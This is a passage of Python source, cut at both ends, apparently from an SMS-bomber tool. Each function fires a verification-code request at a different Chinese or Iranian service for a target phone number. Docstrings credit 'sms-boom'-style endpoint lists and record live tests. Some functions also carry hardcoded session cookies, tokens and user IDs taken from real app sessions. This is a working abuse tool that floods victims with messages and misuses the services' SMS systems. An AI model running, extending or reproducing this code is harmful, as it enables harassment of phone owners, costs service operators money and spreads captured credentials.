            logger.info(f'chuangyinzi dry-run：连通性检查异常 {e}')
        return None

    payload = {'appType': '2', 'appVersion': '3.2.4', 'phone': '19900000000', 'codeType': '0'}
    payload['phone'] = phone
    try:
        r = s.post('http://tcapp.chuangyinzi.com/api/code/getcode', data=payload, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'chuangyinzi失败：请求异常 {e}')
        return None

    logger.info(f'----chuangyinzi{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 1 or j.get('success') is True:
        return body
    logger.info(f'chuangyinzi失败：{j.get("message") or j.get("msg") or j.get("code")}')
    return None


def tangke2023(tab, browser, phone, dry_run=True):
    """224 唐科（gateway.tangke2023.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_124，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      POST https://gateway.tangke2023.com/gateway/tangk-user/sms/getVerifyCode
           JSON {"mobile":"<手机号>"}
        -> {"code":0,"msg":"成功"}             # 成功
        非法号 12345 -> 400 手机号格式错误

    成功判定：code == 0。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'tangke2023失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Dart/3.9 (dart:io)', 'system': 'Android', 'version': '2.3.2', 'model': 'prd', 'channel': 'vivo', 'authorization': '', 'content-type': 'application/json'})

    if dry_run:
        try:
            r = s.get('https://gateway.tangke2023.com/', timeout=10)
            logger.info(f'tangke2023 dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'tangke2023 dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://gateway.tangke2023.com/gateway/tangk-user/sms/getVerifyCode',
                   json={'mobile': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'tangke2023失败：请求异常 {e}')
        return None

    logger.info(f'----tangke2023{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 0:
        return body
    logger.info(f'tangke2023失败：{j.get("msg") or j.get("message") or j.get("code")}')
    return None


def robopoet(tab, browser, phone, dry_run=True):
    """225 泊泊（app.robopoet.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_125，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      POST https://app.robopoet.com/api/v1/users/send-code
           JSON {"account":"<手机号>","countryCode":"86"}
        -> 成功 JSON / 非法号 12345 返回手机号错误
    成功判定：code in (0,200) 或 success is True。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'robopoet失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'okhttp/5.4.0', 'deviceType': 'vivo_iPA2375', 'appVersion': '1.2.42', 'channel': 'vivo', 'ua': 'Dalvik/2.1.0 (Linux; U; Android 14; iPA2375 Build/UP1A.231005.007)', 'locale': 'zh', 'deviceId': '', 'platform': 'android', 'authorization': '', 'osVersion': '34', 'appLocation': 'Asia/Shanghai', 'refresh-token': '', 'oaid': '', 'Content-Type': 'application/json; charset=utf-8'})

    if dry_run:
        try:
            r = s.get('https://app.robopoet.com/', timeout=10)
            logger.info(f'robopoet dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'robopoet dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://app.robopoet.com/api/v1/users/send-code',
                   json={'account': phone, 'countryCode': '86'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'robopoet失败：请求异常 {e}')
        return None

    logger.info(f'----robopoet{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') in (0, 200) or j.get('success') is True:
        return body
    logger.info(f'robopoet失败：{j.get("msg") or j.get("message") or j.get("code")}')
    return None


def hhsyl(tab, browser, phone, dry_run=True):
    """226 华夏思源（hxj.hhsyl.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_126，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      POST https://hxj.hhsyl.com/cofoe/app/api/sendVerificationCode
           JSON {"phone":"<手机号>","smsMode":1,"language":"zh-Hans"}
        -> 成功 JSON / 非法号 12345 返回手机号错误
    成功判定：code in (0,200) 或 success is True。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'hhsyl失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'requestSource': 'internal', 'X-Access-Token': '', 'X-Locale-Lang': 'zh-Hans', 'Content-Type': 'application/json'})

    if dry_run:
        try:
            r = s.get('https://hxj.hhsyl.com/', timeout=10)
            logger.info(f'hhsyl dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'hhsyl dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://hxj.hhsyl.com/cofoe/app/api/sendVerificationCode',
                   json={'phone': phone, 'smsMode': 1, 'language': 'zh-Hans'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'hhsyl失败：请求异常 {e}')
        return None

    logger.info(f'----hhsyl{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') in (0, 200) or j.get('success') is True:
        return body
    logger.info(f'hhsyl失败：{j.get("msg") or j.get("message") or j.get("code")}')
    return None


def linqi(tab, browser, phone, dry_run=True):
    """227 林栖（mall-api.linqi0518.cn）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_127，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      POST https://mall-api.linqi0518.cn/mall/api/appLogin/sms
           JSON {"phone":"<手机号>"}
        -> 成功 JSON / 非法号 12345 返回手机号错误
    成功判定：code in (0,200) 或 success is True。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'linqi失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Channel-Source': '2', 'bizPlatform': '2', 'osType': 'Android', 'App-Version': '5.27', 'version': '5.27', 'App-Version-Code': '1036', 'Content-Type': 'application/json'})

    if dry_run:
        try:
            r = s.get('https://mall-api.linqi0518.cn/', timeout=10)
            logger.info(f'linqi dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'linqi dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://mall-api.linqi0518.cn/mall/api/appLogin/sms',
                   json={'phone': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'linqi失败：请求异常 {e}')
        return None

    logger.info(f'----linqi{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') in (0, 200) or j.get('success') is True:
        return body
    logger.info(f'linqi失败：{j.get("msg") or j.get("message") or j.get("code")}')
    return None


def isignet(tab, browser, phone, dry_run=True):
    """230 中安（asms-m.isignet.cn:7676）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_001，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      POST https://asms-m.isignet.cn:7676/ASMSServer/user/sendVerifyCode
           JSON {"mobile":"<手机号>","version":"1.0"}
        -> 成功 JSON / 非法号 12345 返回手机号错误
    成功判定：status == "0000"。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'isignet失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Linux; Android 15; OPD2404 Build/UKQ1.231108.001) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.58 Mobile Safari/537.36', 'Content-Type': 'application/json', 'Referer': 'https://servicewechat.com/wxc15545eddbffa68f/23/page-frame.html'})

    if dry_run:
        try:
            r = s.get('https://asms-m.isignet.cn:7676/', timeout=10)
            logger.info(f'isignet dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'isignet dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://asms-m.isignet.cn:7676/ASMSServer/user/sendVerifyCode',
                   json={'mobile': phone, 'version': '1.0'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'isignet失败：请求异常 {e}')
        return None

    logger.info(f'----isignet{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if str(j.get('status')) == '0000' or j.get('code') in (0, 200) or j.get('success') is True:
        return body
    logger.info(f'isignet失败：{j.get("msg") or j.get("message") or j.get("code")}')
    return None


def weapp91160(tab, browser, phone, dry_run=True):
    """232 就医160（weapp.91160.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_004，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      GET https://weapp.91160.com/user/sendRegisterSms.html?token=...&phone=<手机号>&type=bind&...
        -> {"status":200,"code":"00000000","tokenRefreshInterval":60,"tokenSendTime":900}   # 成功
        非法号 12345 -> {"state":"10000006","msg":"请输入正确手机号"}

    成功判定：status == 200。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'weapp91160失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'content-type': 'application/json;charset=UTF-8', 'traceid': 'guahao/account/person/phone_cd267a6b-17dd-4965-9e84-1ba5a7202971-1759348076080', 'charset': 'utf-8', 'Referer': 'https://servicewechat.com/wx41d50f4960b90df8/417/page-frame.html', 'Cookie': 'PHPSESSID=agh9ou5l00t89t7jpv9roi4n16; city_info=a%3A32%3A%7Bs%3A7%3A%22area_id%22%3Bi%3A3172%3Bs%3A6%3A%22areaId%22%3Bi%3A3172%3Bs%3A9%3A%22parent_id%22%3Bi%3A3157%3Bs%3A8%3A%22parentId%22%3Bi%3A3157%3Bs%3A9%3A%22area_name%22%3Bs%3A6%3A%22%E6%BE%84%E8%BF%88%22%3Bs%3A8%3A%22areaName%22%3Bs%3A6%3A%22%E6%BE%84%E8%BF%88%22%3Bs%3A7%3A%22t_level%22%3Bi%3A100%3Bs%3A6%3A%22tLevel%22%3Bi%3A100%3Bs%3A7%3A%22id_path%22%3Bs%3A12%3A%221%2C3157%2C3172%2C%22%3Bs%3A6%3A%22idPath%22%3Bs%3A12%3A%221%2C3157%2C3172%2C%22%3Bs%3A8%3A%22position%22%3Bi%3A50%3Bs%3A7%3A%22is_used%22%3Bi%3A1%3Bs%3A6%3A%22isUsed%22%3Bi%3A1%3Bs%3A8%3A%22log_stat%22%3Bi%3A0%3Bs%3A7%3A%22logStat%22%3Bi%3A0%3Bs%3A10%3A%22area_level%22%3Bs%3A1%3A%223%22%3Bs%3A9%3A%22areaLevel%22%3Bs%3A1%3A%223%22%3Bs%3A8%3A%22pos_name%22%3Bs%3A6%3A%22%E5%8D%8E%E5%8D%97%22%3Bs%3A7%3A%22posName%22%3Bs%3A6%3A%22%E5%8D%8E%E5%8D%97%22%3Bs%3A3%3A%22hot%22%3Bs%3A1%3A%220%22%3Bs%3A3%3A%22map%22%3Bs%3A20%3A%22110.006754%2C19.738521%22%3Bs%3A9%3A%22area_code%22%3Bs%3A3%3A%22cmx%22%3Bs%3A8%3A%22areaCode%22%3Bs%3A3%3A%22cmx%22%3Bs%3A7%3A%22is_show%22%3Bi%3A1%3Bs%3A6%3A%22isShow%22%3Bi%3A1%3Bs%3A5%3A%22i_key%22%3Bs%3A1%3A%22C%22%3Bs%3A4%3A%22iKey%22%3Bs%3A1%3A%22C%22%3Bs%3A9%3A%22mark_city%22%3Bi%3A0%3Bs%3A8%3A%22markCity%22%3Bi%3A0%3Bs%3A4%3A%22norm%22%3Bs%3A12%3A%22469023000000%22%3Bs%3A8%3A%22unit_sum%22%3Bi%3A9%3Bs%3A7%3A%22unitSum%22%3Bi%3A9%3B%7D; __jsluid_s=332d62db6b38df5af8d84dc3cbfecc4b', 'User-Agent': 'Mozilla/5.0 (Linux; Android 15; OPD2404 Build/UKQ1.231108.001) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.58 Mobile Safari/537.36'})

    if dry_run:
        try:
            r = s.get('https://weapp.91160.com/', timeout=10)
            logger.info(f'weapp91160 dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'weapp91160 dry-run：连通性检查异常 {e}')
        return None

    p = dict({'token': '2da08e26e3c6a3d7efd10df71344bc96', 'user_id': '258636457', 'user_key': 'def0099a78949369cf609a1a7f4328f0HlgOKOrd20251101034653', 'phone': '19900000000', 'type': 'bind', 'captcha': '', 'cid': '100012084', 'channelId': '100012084'}); p['phone'] = phone
    try:
        r = s.get('https://weapp.91160.com/user/sendRegisterSms.html', params=p, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'weapp91160失败：请求异常 {e}')
        return None

    logger.info(f'----weapp91160{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('status') == 200:
        return body
    logger.info(f'weapp91160失败：{j.get("msg") or j.get("state") or j.get("status")}')
    return None


def jiliguala(tab, browser, phone, dry_run=True):
    """233 叽里呱啦（ggr.jiliguala.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_016，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      GET https://ggr.jiliguala.com/api/user/sms?mobile=<手机号>&nonce=1B3B0C71B5E74FBF8187A31EB4D08752
        -> {"code":0,"msgCode":"200","msgContent":"success"}      # 成功
        非法号 12345 -> {"code":-1,"msgCode":"200","msgContent":"success","msg":"参数错误"}

    成功判定：code == 0。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'jiliguala失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}

    if dry_run:
        try:
            r = s.get('https://ggr.jiliguala.com/', timeout=10)
            logger.info(f'jiliguala dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'jiliguala dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.get('https://ggr.jiliguala.com/api/user/sms',
                  params={'mobile': phone, 'nonce': '1B3B0C71B5E74FBF8187A31EB4D08752'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'jiliguala失败：请求异常 {e}')
        return None

    logger.info(f'----jiliguala{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 0:
        return body
    logger.info(f'jiliguala失败：{j.get("msg") or j.get("code")}')
    return None


def kuaishou(tab, browser, phone, dry_run=True):
    """234 快手（id.kuaishou.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_017，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      POST https://id.kuaishou.com/pass/kuaishou/sms/requestMobileCode
           form sid=kuaishou.recharge.web&phone=<手机号>&type=53&countryCode=%2B86
        -> {"result":1,"sid":"kuaishou.recharge.web"}      # 成功
        非法号 12345 -> {"result":100110011,"error_msg":"请输入有效的手机号"}

    成功判定：result == 1。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'kuaishou失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}

    if dry_run:
        try:
            r = s.get('https://id.kuaishou.com/', timeout=10)
            logger.info(f'kuaishou dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'kuaishou dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://id.kuaishou.com/pass/kuaishou/sms/requestMobileCode',
                   data={'sid': 'kuaishou.recharge.web', 'phone': phone, 'type': '53', 'countryCode': '+86'},
                   timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'kuaishou失败：请求异常 {e}')
        return None

    logger.info(f'----kuaishou{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('result') == 1:
        return body
    logger.info(f'kuaishou失败：{j.get("error_msg") or j.get("result")}')
    return None


def duodian(tab, browser, phone, dry_run=True):
    """235 多点（api-game.duodian.cn）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_039，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      POST https://api-game.duodian.cn/api/account/sendVCode
           form phone=<手机号>&type=0
        -> {"code":"0","desc":"ok","data":{"limitTimes":5,"sendTimes":1}}   # 成功
        非法号 12345 -> {"code":"40001","desc":"参数有误,请检查"}

    成功判定：code == "0"。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'duodian失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36', 'token': 'mO6wMb6+aAoXqM6EP7XuzWlCl/9Bb2L6TyNPaFul8oLyooEM11nl/YO0P2GtE9d/0cc/9yjyF18mc7pncw9dQA==', 'deviceid': '9f6748d0a1f1456cbbf0f3ff4c0a7c0f', 'devicetoken': '1D3B4F41B58F48B276D7B66211680A0EA75CEBC3', 'x-versioncode': '3.3.4', 'x-versionnumber': '349', 'screenwidth': '1080', 'x-channel': 'freeoppo', 'devicebrand': 'OnePlus', 'androidid': '5dc50c268766b0b6', 'packagename': 'com.duodian.freehire', 'model': 'PJE110', 'systemversion': '16', 'mainversion': '3.0.6', 'lebianversioncode': '1780398491', 'source': 'android', 'x-apptype': '0', 'buildpacktime': '2026-06-02 19:08:11', 'vendorsystemversion': 'unknown'})

    if dry_run:
        try:
            r = s.get('https://api-game.duodian.cn/', timeout=10)
            logger.info(f'duodian dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'duodian dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://api-game.duodian.cn/api/account/sendVCode',
                   data={'phone': phone, 'type': '0'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'duodian失败：请求异常 {e}')
        return None

    logger.info(f'----duodian{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if str(j.get('code')) == '0':
        return body
    logger.info(f'duodian失败：{j.get("desc") or j.get("code")}')
    return None


def budingscan(tab, browser, phone, dry_run=True):
    """236 不定扫描（www.budingscan.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_042，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      POST https://www.budingscan.com/server/send_msg
           form current_device=A-20a775079b7f9319da11ee72b56d1304b&phone=<手机号>&nationCode=86
        -> {"code":0,"msg":"ok"}                  # 成功
        非法号 12345 -> {"code":10000,"msg":"参数有误"}

    成功判定：code == 0。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'budingscan失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'okhttp/4.9.2', 'Accept': 'application/json;UTF-8', 'X-AI-GATEWAY-APP-ID': '0717955433', 'X-AI-GATEWAY-TIMESTAMP': '1798254197', 'X-AI-GATEWAY-NONCE': 'rcs4uqb70JDDl8Ga', 'X-AI-GATEWAY-SIGNED-HEADERS': 'x-ai-gateway-app-id;x-ai-gateway-timestamp;x-ai-gateway-nonce', 'X-AI-GATEWAY-SIGNATURE': '7Za843tmFVIhcrluKdwwaSTt9OKVxI/ALplxQBUOofc=', 'X-request-id': 'f8dd9d8d-5e2e-4cd9-8d46-38219c247d43', 'X-device-id': 'e088a208-68a9-11f1-b6b6-b49691e04e00', 'X-phone-id': 'A-20a775079b7f9319da11ee72b56d1304b', 'X-uid': '', 'Accept-Language': 'zh-CN', 'X-nation': 'China', 'X-phone-os': 'android', 'X-ver': '3.6.3.0_public', 'X-phone-name': 'PJE110', 'X-brand': 'OnePlus', 'X-package-name': 'com.wibo.bigbang.ocr', 'X-channel': 'oppo'})

    if dry_run:
        try:
            r = s.get('https://www.budingscan.com/', timeout=10)
            logger.info(f'budingscan dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'budingscan dry-run：连通性检查异常 {e}')
        return None

    payload = {'current_device': 'A-20a775079b7f9319da11ee72b56d1304b', 'phone': '19900000000', 'nationCode': '86'}
    payload['phone'] = phone
    try:
        r = s.post('https://www.budingscan.com/server/send_msg', data=payload, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'budingscan失败：请求异常 {e}')
        return None

    logger.info(f'----budingscan{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 0:
        return body
    logger.info(f'budingscan失败：{j.get("msg") or j.get("code")}')
    return None


def zubajiezuhao(tab, browser, phone, dry_run=True):
    """237 租巴姐租号（api-game.zubajiezuhao.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_057，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      POST https://api-game.zubajiezuhao.com/api/account/sendVCode
           form phone=<手机号>&type=0
        -> {"code":"0","desc":"ok","success":true}      # 成功
        非法号 12345 -> {"code":"40001","desc":"参数有误,请检查","success":false}

    成功判定：code == "0"。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'zubajiezuhao失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36', 'token': 'F+nFFZSjs28m7/JrEEH3nd+h49LUaCMV8WjMvVZKiWn02all8xZjUWkr+5iriqs/HrK7LtQTSIKziJFJeH6ftw==', 'deviceid': 'adfc6f1f9b4d4e7495822b74e1ae3d60', 'devicetoken': '7FCD6CE440D68B6FFA9C7FDB515C919972C3545C', 'x-versioncode': '1.0.5', 'x-versionnumber': '105', 'screenwidth': '1080', 'x-channel': 'zuhaohuoppo', 'devicebrand': 'OnePlus', 'androidid': '30df061e4147d019', 'packagename': 'com.ddxf.c.zhhu', 'model': 'PJE110', 'lebianversioncode': '105', 'systemversion': '16', 'vendorsystemversion': 'unknown'})

    if dry_run:
        try:
            r = s.get('https://api-game.zubajiezuhao.com/', timeout=10)
            logger.info(f'zubajiezuhao dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'zubajiezuhao dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://api-game.zubajiezuhao.com/api/account/sendVCode',
                   data={'phone': phone, 'type': '0'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'zubajiezuhao失败：请求异常 {e}')
        return None

    logger.info(f'----zubajiezuhao{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if str(j.get('code')) == '0':
        return body
    logger.info(f'zubajiezuhao失败：{j.get("desc") or j.get("code")}')
    return None


def yaofangwang(tab, browser, phone, dry_run=True):
    """238 药房网（pub.yaofangwang.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_003，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      GET https://pub.yaofangwang.com/4000/4000/0/guest.account.sendSMS?mobile=<手机号>&type=1&...
        -> {"code":1,"result":true,"msg":null}      # 成功
        非法号 12345 -> {"code":-1,"msg":"手机号格式不正确"}

    成功判定：code == 1。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'yaofangwang失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'content-type': 'application/json', 'charset': 'utf-8', 'Referer': 'https://servicewechat.com/wx22c626a6d6d0f593/230/page-frame.html', 'Cookie': '', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'})

    if dry_run:
        try:
            r = s.get('https://www.yaofangwang.com/', timeout=10)
            logger.info(f'yaofangwang dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'yaofangwang dry-run：连通性检查异常 {e}')
        return None

    p = dict({'mobile': '19900000000', 'type': '1', 'get_from': 'wx_miniapp_1', '__client': 'app_wx', 'app_version': '7.1.59', 'osVersion': 'miniapp', 'deviceName': 'OPD2404', 'os': 'android', 'version': '8.0.63', 'market': 'OnePlus', 'networkType': 'true', 'lat': '31.221140483329414', 'lng': '121.54408972227351', 'user_city_name': '上海市', 'user_region_id': '', 'idfa': 'wx_0e1Y0WZv3PVNI53p184w3mWmrZ0Y0WZZ', 'device_no': 'wx_0e1Y0WZv3PVNI53p184w3mWmrZ0Y0WZZ'}); p['mobile'] = phone
    try:
        r = s.get('https://pub.yaofangwang.com/4000/4000/0/guest.account.sendSMS', params=p, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'yaofangwang失败：请求异常 {e}')
        return None

    logger.info(f'----yaofangwang{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 1:
        return body
    logger.info(f'yaofangwang失败：{j.get("msg") or j.get("code")}')
    return None


def ps818(tab, browser, phone, dry_run=True):
    """239 818PS（818ps.com）——来自 GitHub Resornesy/YY-Free 的 sms 接口清单（YY-Free 1.0.21 解码后 api_list 第 x 条）

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      GET https://818ps.com/site-api/send-tel-login-code?num=<手机号>&codeImg=undefined
        -> {"stat":2,"sendsuccesscount":99999,"type":"tel","message":"已经成功发送或超过0次"}   # 成功
        非法号 12345 -> {"stat":-10,"sendcount":0,"msg":"手机号码有误，请重新输入"}

    成功判定：stat == 2。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'ps818失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36'})

    if dry_run:
        try:
            r = s.get('https://818ps.com/', timeout=10)
            logger.info(f'ps818 dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'ps818 dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.get('https://818ps.com/site-api/send-tel-login-code',
                  params={'num': phone, 'codeImg': 'undefined'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'ps818失败：请求异常 {e}')
        return None

    logger.info(f'----ps818{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('stat') == 2:
        return body
    logger.info(f'ps818失败：{j.get("msg") or j.get("message") or j.get("stat")}')
    return None


def balad(tab, browser, phone, dry_run=True):
    """240 balad.ir —— 来自 GitHub TheBitGlitch/salvo-endpoints 的 endpoints.json 捕获重放
    （伊朗号码池：phone = "9" + 9 位随机数字（10 位），模板中会拼成 0{phone} / 98{phone}）。

    2026-12-26 实测（随机伊朗号 + 非法号 12345 双测）：
      POST https://account.api.balad.ir/api/web/auth/login/
    成功判定：j.get("result") == "success"。
    """
    p = phone[1:] if phone.startswith('0') and len(phone) == 11 else phone
    try:
        import requests
    except Exception as e:
        logger.info(f'balad失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36'})

    if dry_run:
        try:
            r = s.get('https://balad.ir/', timeout=10)
            logger.info(f'balad dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'balad dry-run：连通性检查异常 {e}')
        return None

    try:
        payload = json.loads('{"phone_number": "0{phone}", "os_type": "W"}'.replace('{phone}', p))
        r = s.post('https://account.api.balad.ir/api/web/auth/login/'.replace('{phone}', p), json=payload, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'balad失败：请求异常 {e}')
        return None

    logger.info(f'----balad{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        j = {}
    if j.get("result") == "success":
        return body
    logger.info(f'balad失败：{str(j)[:120]}')
    return None


def aloghesti(tab, browser, phone, dry_run=True):
    """241 aloghesti.com —— 来自 GitHub TheBitGlitch/salvo-endpoints 的 endpoints.json 捕获重放
